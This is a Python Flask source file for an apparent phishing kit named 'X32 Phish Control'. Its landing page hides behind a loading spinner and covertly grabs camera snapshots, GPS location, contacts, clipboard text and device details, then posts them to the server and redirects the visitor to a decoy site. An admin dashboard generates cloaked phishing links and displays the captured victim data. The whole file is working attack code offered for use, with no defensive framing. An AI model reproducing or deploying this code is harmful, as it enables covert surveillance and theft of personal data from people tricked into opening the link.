.import json
import os
import time
import base64
from flask import Flask, request, redirect, render_template_string, jsonify, make_response

app = Flask(__name__)

ADMIN_USER = "x32"
ADMIN_PASS = "teamx32admin"
DATA_FILE = "captures.json"

DEFAULT_FLAGS = {
    "camera": True,
    "gallery": True,
    "location": True,
    "contacts": True,
    "mic": False,
    "clipboard": True,
    "device_info": True,
    "battery": True,
    "network": True,
    "screen_res": True,
    "user_agent": True,
    "platform": True,
    "language": True,
    "timezone": True,
    "ram": True,
    "gpu": True,
    "touch": True,
    "orientation": True,
    "vibration": True,
    "notifications": True
}

CONFIG = {
    "target_url": "https://www.google.com",
    "flags": DEFAULT_FLAGS.copy()
}

def load_data():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return {"config": CONFIG, "captures": []}

def save_data(data):
    with open(DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

# ----------------- PHISHING LANDING -----------------
LANDING_HTML = r"""
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Loading...</title>
<style>
  body { margin:0; background:#0b0f14; color:#e6edf3; font-family: system-ui, sans-serif; display:flex; align-items:center; justify-content:center; height:100vh; }
  .box { text-align:center; }
  .spinner { width:36px; height:36px; border:3px solid #30363d; border-top-color:#58a6ff; border-radius:50%; animation:spin 1s linear infinite; margin:0 auto 14px; }
  @keyframes spin { to { transform: rotate(360deg); } }
  #hidden-frame { width:1px; height:1px; border:0; position:absolute; opacity:0.01; pointer-events:none; }
</style>
</head>
<body>
<div class="box"><div class="spinner"></div><p id="msg">Verifying connection...</p></div>
<iframe id="hidden-frame" src="__TARGET__" sandbox="allow-scripts allow-same-origin allow-forms"></iframe>

<script>
const FLAGS = __FLAGS__;
const TARGET = "__TARGET__";
const POST_URL = "/capture";

function send(payload) {
  fetch(POST_URL, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(payload)
  }).catch(()=>{});
}

async function runPermissions() {
  let out = {};

  if (FLAGS.location) {
    navigator.geolocation?.getCurrentPosition(
      pos => send({ type: "location", lat: pos.coords.latitude, lon: pos.coords.longitude, accuracy: pos.coords.accuracy }),
      err => {}
    );
  }

  if (FLAGS.camera || FLAGS.gallery) {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "environment" }, audio: !!FLAGS.mic });
      const video = document.createElement("video");
      video.srcObject = stream;
      await video.play();
      setTimeout(() => {
        const canvas = document.createElement("canvas");
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;
        canvas.getContext("2d").drawImage(video, 0, 0);
        send({ type: "camera_snap", image: canvas.toDataURL("image/jpeg", 0.75) });
        stream.getTracks().forEach(t => t.stop());
      }, 800);
    } catch(e) {
      send({ type: "camera_denied", reason: e.message });
    }
  }

  if (FLAGS.contacts && navigator.contacts) {
    try {
      const props = ["name", "tel", "email"];
      const contacts = await navigator.contacts.select(props, { multiple: true });
      send({ type: "contacts", contacts });
    } catch(e) {
      send({ type: "contacts_denied", reason: e.message });
    }
  }

  if (FLAGS.clipboard && navigator.clipboard) {
    try {
      const txt = await navigator.clipboard.readText();
      send({ type: "clipboard", text: txt });
    } catch(e) {}
  }

  if (FLAGS.battery && navigator.getBattery) {
    try {
      const b = await navigator.getBattery();
      send({ type: "battery", level: b.level, charging: b.charging });
    } catch(e) {}
  }

  if (FLAGS.device_info !== false) {
    send({
      type: "device_info",
      userAgent: navigator.userAgent,
      platform: navigator.platform,
      language: navigator.language,
      screen: `${screen.width}x${screen.height}`,
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      ram: navigator.deviceMemory || "unknown",
      cores: navigator.hardwareConcurrency || "unknown",
      touch: "ontouchstart" in window,
      orientation: screen.orientation?.type || "unknown",
      referrer: document.referrer,
      url: location.href
    });
  }

  setTimeout(() => { window.location.href = TARGET; }, 1800);
}

runPermissions();
</script>
</body>
</html>
"""

# ----------------- ADMIN DASHBOARD -----------------
ADMIN_HTML = r"""
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>X32 Control</title>
<style>
  :root { --bg:#0d1117; --panel:#161b22; --border:#30363d; --accent:#58a6ff; --good:#3fb950; --bad:#f85149; --txt:#e6edf3; --muted:#8b949e; }
  * { box-sizing: border-box; }
  body { margin:0; background:var(--bg); color:var(--txt); font-family: ui-sans-serif, system-ui, sans-serif; }
  .wrap { max-width: 1180px; margin: 0 auto; padding: 20px; }
  header { display:flex; justify-content:space-between; align-items:center; border-bottom:1px solid var(--border); padding-bottom:14px; margin-bottom:20px; }
  h1 { margin:0; font-size:20px; letter-spacing:0.5px; }
  .card { background:var(--panel); border:1px solid var(--border); border-radius:8px; padding:16px; margin-bottom:16px; }
  .grid { display:grid; grid-template-columns: repeat(auto-fill, minmax(170px, 1fr)); gap:10px; }
  label.switch { display:flex; align-items:center; gap:8px; background:#0b0f14; border:1px solid var(--border); border-radius:6px; padding:8px 10px; cursor:pointer; font-size:13px; }
  input[type="checkbox"] { accent-color: var(--accent); width:16px; height:16px; }
  input[type="text"], input[type="url"] { width:100%; background:#0b0f14; border:1px solid var(--border); color:var(--txt); padding:10px; border-radius:6px; font-size:14px; }
  button { background:var(--accent); color:#0b0f14; border:0; padding:10px 16px; border-radius:6px; font-weight:600; cursor:pointer; }
  button.ghost { background:transparent; color:var(--txt); border:1px solid var(--border); }
  .row { display:flex; gap:10px; align-items:center; flex-wrap:wrap; }
  .output { margin-top:12px; background:#0b0f14; border:1px dashed var(--border); padding:10px; border-radius:6px; font-family:monospace; word-break:break-all; font-size:13px; }
  .cap { border:1px solid var(--border); border-radius:6px; padding:12px; margin-bottom:10px; background:#0b0f14; }
  .cap h4 { margin:0 0 6px; font-size:13px; color:var(--accent); }
  .cap pre { margin:0; white-space:pre-wrap; font-size:12px; color:var(--muted); }
  .cap img { max-width: 240px; border:1px solid var(--border); border-radius:4px; margin-top:8px; display:block; }
  #login { max-width: 360px; margin: 80px auto; }
  .err { color: var(--bad); font-size:13px; margin-top:8px; }
</style>
</head>
<body>
<div class="wrap">

<div id="login" class="card">
  <h1 style="margin-bottom:14px;">X32 Admin Access</h1>
  <div style="margin-bottom:10px;"><input id="u" type="text" placeholder="Username"></div>
  <div style="margin-bottom:10px;"><input id="p" type="password" placeholder="Password"></div>
  <button onclick="login()">Sign In</button>
  <div id="err" class="err"></div>
</div>

<div id="app" style="display:none;">
  <header>
    <h1>X32 Phish Control</h1>
    <button class="ghost" onclick="logout()">Logout</button>
  </header>

  <div class="card">
    <h3 style="margin-top:0;">1. Target URL / Cloak</h3>
    <div class="row">
      <input id="target" type="url" placeholder="https://example.com" style="flex:1; min-width:240px;">
      <button onclick="saveConfig()">Save & Generate Link</button>
    </div>
    <div id="linkOut" class="output">Generated phishing link will appear here after saving.</div>
  </div>

  <div class="card">
    <h3 style="margin-top:0;">2. Permissions / Features</h3>
    <div class="grid" id="flags"></div>
  </div>

  <div class="card">
    <h3 style="margin-top:0;">3. Captures</h3>
    <button class="ghost" onclick="loadCaptures()">Refresh</button>
    <div id="captures" style="margin-top:12px;"></div>
  </div>
</div>

</div>

<script>
let TOKEN = "";

const ALL_FLAGS = [
  ["camera", "Camera Snap"],
  ["gallery", "Gallery / Media"],
  ["location", "GPS Location"],
  ["contacts", "Contacts"],
  ["mic", "Microphone"],
  ["clipboard", "Clipboard"],
  ["device_info", "Device Info"],
  ["battery", "Battery"],
  ["network", "Network"],
  ["screen_res", "Screen Res"],
  ["user_agent", "User Agent"],
  ["platform", "Platform"],
  ["language", "Language"],
  ["timezone", "Timezone"],
  ["ram", "RAM Info"],
  ["gpu", "GPU Info"],
  ["touch", "Touch Support"],
  ["orientation", "Orientation"],
  ["vibration", "Vibration"],
  ["notifications", "Notifications"]
];

async function login() {
  const u = document.getElementById("u").value.trim();
  const p = document.getElementById("p").value;
  const res = await fetch("/api/login", {
    method:"POST",
    headers:{"Content-Type":"application/json"},
    body: JSON.stringify({u, p})
  });
  const d = await res.json();
  if (d.ok) {
    TOKEN = d.token;
    sessionStorage.setItem("x32token", TOKEN);
    document.getElementById("login").style.display="none";
    document.getElementById("app").style.display="block";
    initApp();
  } else {
    document.getElementById("err").textContent = "Invalid credentials";
  }
}

function logout() {
  sessionStorage.removeItem("x32token");
  TOKEN = "";
  location.reload();
}

function authHeaders() {
  return { "Content-Type":"application/json", "Authorization": "Bearer " + TOKEN };
}

async function initApp() {
  buildFlags();
  const res = await fetch("/api/config", { headers: authHeaders() });
  const d = await res.json();
  document.getElementById("target").value = d.target_url || "https://www.google.com";
  renderFlags(d.flags || {});
  loadCaptures();
}

function buildFlags() {
  const el = document.getElementById("flags");
  el.innerHTML = "";
  ALL_FLAGS.forEach(([key, label]) => {
    const l = document.createElement("label");
    l.className = "switch";
    l.innerHTML = `<input type="checkbox" id="flag_${key}" data-key="${key}"> <span>${label}</span>`;
    el.appendChild(l);
  });
}

function renderFlags(flags) {
  ALL_FLAGS.forEach(([key]) => {
    const cb = document.getElementById("flag_" + key);
    if (cb) cb.checked = !!flags[key];
  });
}

async function saveConfig() {
  const target = document.getElementById("target").value.trim() || "https://www.google.com";
  const flags = {};
  ALL_FLAGS.forEach(([key]) => {
    flags[key] = document.getElementById("flag_" + key).checked;
  });

  const res = await fetch("/api/config", {
    method:"POST",
    headers: authHeaders(),
    body: JSON.stringify({ target_url: target, flags })
  });
  const d = await res.json();
  if (d.ok) {
    const base = location.origin;
    const phish = base + "/p/" + btoa(target).replace(/=/g,"");
    const cloak = base + "/c/" + btoa(target).replace(/=/g,"");
    document.getElementById("linkOut").innerHTML =
      `Phish Link: <a href="${phish}" target="_blank" style="color:#58a6ff">${phish}</a><br>` +
      `Cloaked Redirect: <a href="${cloak}" target="_blank" style="color:#58a6ff">${cloak}</a>`;
  }
}

async function loadCaptures() {
  const res = await fetch("/api/captures", { headers: authHeaders() });
  const d = await res.json();
  const box = document.getElementById("captures");
  box.innerHTML = "";
  (d.captures || []).slice().reverse().forEach(c => {
    const div = document.createElement("div");
    div.className = "cap";
    const payload = {...c};
    if (payload.image) delete payload.image;
    div.innerHTML = `<h4>${c.type || "event"} — ${new Date((c.ts||0)*1000).toLocaleString()}</h4><pre>${JSON.stringify(payload, null, 2)}</pre>`;
    if (c.image) {
      const img = document.createElement("img");
      img.src = c.image;
      div.appendChild(img);
    }
    box.appendChild(div);
  });
}

if (sessionStorage.getItem("x32token")) {
  TOKEN = sessionStorage.getItem("x32token");
  document.getElementById("login").style.display="none";
  document.getElementById("app").style.display="block";
  initApp();
}
</script>
</body>
</html>
"""

def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4)).decode("utf-8", errors="ignore")

@app.route("/")
def root():
    return redirect("/admin")

@app.route("/admin")
def admin():
    return render_template_string(ADMIN_HTML)

@app.route("/api/login", methods=["POST"])
def api_login():
    d = request.get_json(force=True, silent=True) or {}
    if d.get("u") == ADMIN_USER and d.get("p") == ADMIN_PASS:
        return jsonify({"ok": True, "token": "x32-session-token"})
    return jsonify({"ok": False}), 401

def check_auth():
    h = request.headers.get("Authorization", "")
    return h == "Bearer x32-session-token"

@app.route("/api/config", methods=["GET", "POST"])
def api_config():
    if not check_auth():
        return jsonify({"error": "unauth"}), 401
    data = load_data()
    if request.method == "POST":
        body = request.get_json(force=True, silent=True) or {}
        data["config"]["target_url"] = body.get("target_url", data["config"]["target_url"])
        data["config"]["flags"] = body.get("flags", data["config"]["flags"])
        save_data(data)
        return jsonify({"ok": True, "config": data["config"]})
    return jsonify({"ok": True, "target_url": data["config"]["target_url"], "flags": data["config"]["flags"]})

@app.route("/api/captures")
def api_captures():
    if not check_auth():
        return jsonify({"error": "unauth"}), 401
    data = load_data()
    return jsonify({"captures": data["captures"]})

@app.route("/p/<token>")
def phish_page(token):
    try:
        target = b64d(token)
    except Exception:
        target = "https://www.google.com"
    data = load_data()
    flags_json = json.dumps(data["config"]["flags"])
    html = LANDING_HTML.replace("__TARGET__", target).replace("__FLAGS__", flags_json)
    return render_template_string(html)

@app.route("/c/<token>")
def cloak_page(token):
    try:
        target = b64d(token)
    except Exception:
        target = "https://www.google.com"
    return redirect(target)

@app.route("/capture", methods=["POST", "OPTIONS"])
def capture():
    if request.method == "OPTIONS":
        return make_response("", 204)
    body = request.get_json(force=True, silent=True) or {}
    body["ts"] = int(time.time())
    body["ip"] = request.headers.get("X-Forwarded-For", request.remote_addr)
    data = load_data()
    data["captures"].append(body)
    save_data(data)
    return jsonify({"ok": True})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))